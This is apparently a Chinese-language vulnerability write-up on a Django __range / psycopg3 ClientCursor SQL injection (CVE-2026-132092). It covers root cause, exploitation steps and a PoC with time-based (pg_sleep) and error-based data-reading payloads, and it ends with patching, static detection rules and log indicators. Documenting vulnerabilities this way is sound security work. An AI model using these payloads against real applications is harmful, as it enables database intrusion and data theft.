---
id: web-python-framework-django-range-alias-percent-placeholder-sqli
title: Django ORM __range 三值 + 含 %s 的别名或 JSON key transform 吸收多余参数，psycopg3 ClientCursor 在双引号标识符内替换 %s 实现 SQL 注入（CVE-2026-132092）
type: scenario
domain: web
path: web/python/framework
technique: django-range-alias-percent-placeholder-sqli
tags:
- django
- python
- sqli
- orm
- range-lookup
- alias
- jsonfield
- key-transform
- psycopg
- clientcursor
- postgresql
- placeholder
- cve-2026-132092
cve:
- CVE-2026-132092
affected_versions: Django 6.1.x < 6.1.4、6.0.x < 6.0.11、5.2.x < 5.2.20（修复于 6.1.4 / 6.0.11 / 5.2.20；5.1.x/5.0.x/4.2.x 未评估，可能受影响）
severity: high
confidence: high
status: verified
created: '2026-12-25'
updated: '2026-12-25'
verification:
  verified_by: verifier-V1548
  verified_at: '2026-12-25T19:13:49+08:00'
  notes: 已对照原文与全部图片核对；CVE-2026-132092、受影响区间（6.1<6.1.4、6.0<6.0.11、5.2<5.2.20，5.1/5.0/4.2 未评估）、载荷、报错与原文截图一致；affected_versions 与 cve 保留。
url: /docs/web/python/framework/web-python-framework-django-range-alias-percent-placeholder-sqli/
draft: false
kb_aliases:
- CVE-2026-132092
- Django __range SQL注入
- Django range lookup 注入
- 百分号别名 SQL注入
- JSON key transform %s 注入
- psycopg ClientCursor 标识符占位符
- Django 6.1.3 SQL注入
- 占位符计数不匹配 SQL注入
---

## 一句话结论

Django 受影响版本中，`__range` 收到三个（或更多）值列表时，`Range.get_rhs_op()` 只把前两个值格式化进 `BETWEEN %s AND %s`，第三个参数却仍留在参数表里；若 SELECT 里恰有一个含 `%s` 的列别名（写死的 `annotate(**{"x%sy": ...})`，或 `values()` 里用户 key 生成的 `data__x%sy` JSON key transform），这个 `%s` 就吸收多出的参数，使占位符数与参数数对齐。默认走客户端绑定的 psycopg3 `ClientCursor` 按 SQL 文本顺序替换 `%s`（不区分是否在双引号标识符内），参数以单引号字面量原样填入（其中 `"` 不转义），于是第一个 range 值里的 `"` 提前闭合别名标识符，`,` 之后成为新的 SELECT 表达式——可 `pg_sleep` 延迟、可用标量子查询 `CAST` 报错把其他表数据带进错误信息（CVE-2026-132092）。

## 原理

- **`Range` 截断右值造成「参数多一个」**：6.1.3 的 `Range.get_rhs_op()`（`lookups.py` L657-662）是 `return "BETWEEN %s AND %s" % (rhs[0], rhs[1])`；而父类 `FieldGetDbPrepValueIterableMixin.batch_process_rhs()` 对三个直接值会生成 3 个 `%s` 片段和 3 个参数。`get_rhs_op` 只取前两个片段，SQL 只剩 2 个占位符、参数有 3 个 → psycopg 客户端绑定阶段抛 `ProgrammingError: the query has 2 placeholders but 3 parameters were passed`（无 `%` 别名的 `range3_nopercent` 即此现象）。
- **别名里的 `%s` 补上第三个占位符**：`annotate(**{"x%sy": Lower("name")})` 生成 `LOWER("l_item"."name") AS "x%sy"`；别名 `%s` + `BETWEEN` 两个 `%s` = 3 个占位符，对上 3 个参数 `('alpha','beta','gamma')`。别名里的 `%` 在 6.1.3 只触发 `Query.check_alias()` 的弃用警告（`RemovedInDjango2028Warning`），`FORBIDDEN_ALIAS_PATTERN` 不含 `%`，不会拒绝（原文用 `warnings.simplefilter("ignore")` 压掉警告）。替换顺序按 SQL 文本：别名拿到第一个参数 `alpha`，`BETWEEN` 拿到 `beta`、`gamma`；`COMPOSED` 里别名变成 `"x'alpha'y"`，结果从 `['alpha','beta']` 变成 `['beta','gamma']`。
- **JSON key transform 变体**：`values("name", f"data__{key}")`（key=`x%sy`）生成 `("l_item"."data" -> %s) AS "data__x%sy"`；占位符 = JSON 路径 1 + 别名 1 + `BETWEEN` 2 = 4，参数 `('x%sy','alpha','beta','gamma')`，替换顺序：JSON 路径←`'x%sy'`、别名←`'alpha'`、`BETWEEN`←`'beta'`,`'gamma'`，别名变成 `"data__x'alpha'y"`。
- **psycopg3 `ClientCursor` 的文本替换不懂 SQL 引号**：Django 6.1.3 PostgreSQL 后端 `class Cursor(CursorMixin, Database.ClientCursor)`；`postgresql/features.py` 的 `uses_server_side_binding` 仅在 `is_psycopg3 and OPTIONS["server_side_binding"] is True` 时为真（默认 False → 客户端绑定）。`ClientCursor` 在客户端按 SQL 文本顺序把 `%s` 换成单引号字面量：双引号标识符里的 `%s` 也算占位符；替换值里的 `"` 原样写入。用 psycopg 3.3.10 的 `ClientCursor` 单测 `SELECT %s AS "x%sy"`：只给 1 个参数报 `the query has 2 placeholders but 1 parameters were passed`；给 `('v','a')` 得列名 `["x'a'y"]`；给 `('v','p" , 42 AS "s')` 得两列 `["x'p","s'y"]` 与值 `('v', 42)`。
- **标识符闭合 → 新 SELECT 表达式**：range 的第一个值就是别名的占位符参数。载荷 `p" , pg_sleep(2)::text AS "s` 把 `"x%sy"` 填成 `"x'p" , pg_sleep(2)::text AS "s'y"`：`p` 后的 `"` 闭合 `"x'p"`，逗号引出新 SELECT 表达式，余下的 `'s'y"` 开新标识符；`WHERE` 的 `BETWEEN` 仍用 `'b'`、`'c'`（命中 beta）。
- **报错带出数据**：载荷 `p" , (SELECT CAST(val AS integer) FROM l_vault WHERE k=$$db_owner$$)::text AS "s`，用 PostgreSQL 美元引号 `$$...$$` 避免单引号被 psycopg 翻倍；标量子查询把 `l_vault.val` 转 integer 失败，`DataError: invalid input syntax for type integer: "lab-value-9c1f"` 直接把值写进错误信息。能读到的对象取决于连接角色权限（实验角色 `nl` 是 `django_lab` 的 owner；换权限更小的角色，可读对象随之减少）。
- **SQLite 为何不成立**：SQLite 后端 `convert_query()` 用 `FORMAT_QMARK_REGEX = (?<!%)%s` 把 `%s` 一律换成 `?`，`"x%sy"` 变成 `"x?y"`（标识符里的 `?` 只是普通字符），SQLite 只看到 `BETWEEN` 的 2 个 `?` 与 3 个参数 → `ProgrammingError: Incorrect number of bindings supplied. The current statement uses 2, and there are 3 supplied.`。
- **单引号字面量不妨碍别名合法性**：别名占位符被换成单引号字面量后嵌在 `"…"` 中，单引号不会影响双引号标识符的合法性，所以 `'alpha'` 正常成别名（`"x'alpha'y"`）；只有在参数里带 `"` 才会闭合标识符。

## 触发条件

- Django 受影响版本（6.1.x < 6.1.4、6.0.x < 6.0.11、5.2.x < 5.2.20；5.1.x/5.0.x/4.2.x 未评估）。
- PostgreSQL 后端 + psycopg3，且未设 `OPTIONS["server_side_binding"]=True`（默认 `uses_server_side_binding=False`，走 `ClientCursor` 客户端 `%s` 替换）。
- `__range` 的右值来自可传数组/列表的参数（如 `request.GET.getlist("range")`、API 数组参数），攻击者能传入 ≥3 个值。
- 同一查询的 SELECT 中存在含 `%s` 的列别名：`annotate()`/`alias()` 的别名字典键含 `%`（如 `x%sy`，**写死在代码里也成立**），或 `values()`/`values_list()` 的 key transform 含 `%`（如 `data__x%sy`，可由 `f"data__{key}"` 用户 key 生成）。
- 结果或数据库错误可回显（`DEBUG=True` 下 `connection.queries` 还能看到 `COMPOSED` 替换后的 SQL）；无回显时可用 `pg_sleep` 时间盲注。

## 利用步骤

1. 确认版本与后端：`django.get_version()`、psycopg 版本；确认未配置 `OPTIONS["server_side_binding"]=True`。
2. 找 `__range` 右值可控的接口：`bounds = request.GET.getlist("range")` → `filter(name__range=bounds)`，或 API 按数组解析范围参数。
3. 确认/提供含 `%s` 的别名：`annotate(**{"x%sy": Lower("name")})` 写死即可；或 `values("name", f"data__{key}")` 且 key 可取 `x%sy`；或 `values()` 的 JSON key transform `data__x%sy`。
4. 传三个 range 值，第一个为 `p" , pg_sleep(2)::text AS "s`，其余 `b`、`c`；观察耗时约 2 秒（HTTP 200）。打补丁的 6.1.4 会返回 HTTP 500 / 编译期 `ValueError: too many values to unpack (expected 2, got 3)`。
5. 数据外带：第一个 range 值改为 `p" , (SELECT CAST(val AS integer) FROM l_vault WHERE k=$$db_owner$$)::text AS "s`，从 `DataError` 错误信息读值；或改表名/条件，用 `pg_sleep` 做时间盲注。
6. 有回显时可直接看到结果列变化与 WHERE 命中行数（示例 ROWS 1 `['beta']`）。

## PoC

```python
# 环境：Django 6.1.3，PostgreSQL，psycopg 3.3.10（默认 ClientCursor）
PAYLOAD_SLEEP = 'p" , pg_sleep(2)::text AS "s'
PAYLOAD_READ  = 'p" , (SELECT CAST(val AS integer) FROM l_vault WHERE k=$$db_owner$$)::text AS "s'

# 1) annotate 别名写死 %s，只控制 range 列表
Item.objects.annotate(**{"x%sy": Lower("name")}).filter(name__range=[PAYLOAD_SLEEP, "b", "c"])
# SQL: SELECT ..., LOWER("l_item"."name") AS "x%sy" FROM "l_item"
#      WHERE "l_item"."name" BETWEEN %s AND %s
# PARAMS: ('p" , pg_sleep(2)::text AS "s', 'b', 'c')
# COMPOSED: ... AS "x'p" , pg_sleep(2)::text AS "s'y" ... BETWEEN 'b' AND 'c'
# → ROWS: 1 ['beta']，ELAPSED: 2.00s

# 2) values() JSON key transform（key 默认 x%sy，views 里 f"data__{key}"）
Item.objects.values("name", "data__x%sy").filter(name__range=[PAYLOAD_SLEEP, "b", "c"])
# SQL: SELECT "name", ("data" -> %s) AS "data__x%sy" ... BETWEEN %s AND %s
# PARAMS: ('x%sy', 'p" , pg_sleep(2)::text AS "s', 'b', 'c') → 2.00s

# 3) 报错带出数据
Item.objects.annotate(**{"x%sy": Lower("name")}).filter(name__range=[PAYLOAD_READ, "b", "c"])
# → DataError: invalid input syntax for type integer: "lab-value-9c1f"
```

## 变体与关联

- 关联 [[web-python-framework-django-in-split-bilateral-transform-alias-percent-sqli]]：CVE-2026-132092 的第二条路径（`__in` 分片 + bilateral transform + None 的 `zip` 截断）。
- 关联 [[web-generic-sqli-psycopg-clientcursor-quoted-identifier-placeholder]]：psycopg3 `ClientCursor` 在双引号标识符内替换 `%s` 的通用原语（本卡只讲 Django `__range` 触发）。
- 关联 [[web-python-framework-django-annotate-kwargs-alias-sqli]]（CVE-2022-28346，别名字典键未过 `check_alias` 直拼引号）、[[web-python-framework-django-jsonfield-keytransform-sqli-cve-2019-14234]]（CVE-2019-14234，`KeyTransform.as_sql` 用 `%` 格式化拼 `key_name`）；[[web-generic-sqli-pdo-emulated-prepare-identifier]] 是同一类「客户端占位符文本替换不区分标识符」的 PHP 思路。
- 变体：`values_list()`、`alias()`（只加别名）同样可提供 `%s` 别名；别名写死时攻击者只需控制 range 列表；`annotate(**{"x%sy": ...})` 的 `%` 只触发弃用警告。
- 边界：SQLite 后端把 `%s` 换成 `?`，标识符内 `?` 不算绑定，只报绑定数错误；Oracle 的 `quote_name()` 会把 `%` 写成 `%%`（在 `(query % args)` 阶段还原），别名 `%s` 不成为占位符；修复版本在 SQL 生成阶段抛 `ValueError`，SQL 不会到达 PostgreSQL；其他数据库后端未在原文测试。

## 检测与防御

- **升级**：6.1.4 / 6.0.11 / 5.2.20 或以上；5.1.x/5.0.x/4.2.x 未评估，按不受支持处理。补丁：`Range.get_rhs_op()` 改为 `start, end = rhs`（右值不是正好两个就 `ValueError`），`batch_process_rhs()` 的 `zip` 加 `strict=True`。
- **代码**：`__range` 右值强制恰好两个元素（`if len(bounds) != 2: return 400`）；`values()`/`values_list()` 的 key transform、`annotate()`/`alias()` 的别名不要用外部输入拼，改用白名单（如 `ALLOWED_KEYS = {"xkey"}`）。
- **静态排查**（原文 `detect_django_sqli.py` 的 R1–R5）：R1 `requirements*.txt`/`pyproject.toml` 声明的 Django 版本低于修复版本（支持 `==`/`>=`/`~=`）；R2 `annotate()`/`alias()`/`values()` 的 `**{...}` 别名字典键含 `%`，或 `values()`/`values_list()` 位置参数 key transform 含 `%`；R3 `filter()`/`exclude()` 的 `__range` 右值不是两元素字面量（变量、`getlist()` 结果、三元素列表）；R4 `bilateral=True` 自定义 transform 与 `__in` 分片组合（`max_in_list_size()` 非 None）；R5 `values()`/`values_list()` 位置参数出现 f-string 或字符串拼接的动态 key transform。原文样例：脆弱项目输出 6 条（R1–R5，exit 1），干净项目 `FINDINGS: 0 (clean)`（exit 0）。
- **日志线索**：`the query has 2 placeholders but 3 parameters were passed` 或 `the query has 1 placeholders but 2 parameters were passed` 说明附近有参数数量不匹配；有 `%s` 别名时数量对齐、查询正常执行，日志不会出现这两条。
- **运行时**：原文指出是否走客户端绑定由 psycopg3 的 `OPTIONS["server_side_binding"]` 控制（默认 False）；打开服务端绑定是否完全阻断该注入原文未实测，仍须以升级+输入校验为主。
- **权限**：注入能读到的对象取决于数据库连接角色（最小权限），限制应用账号权限可缩小影响。
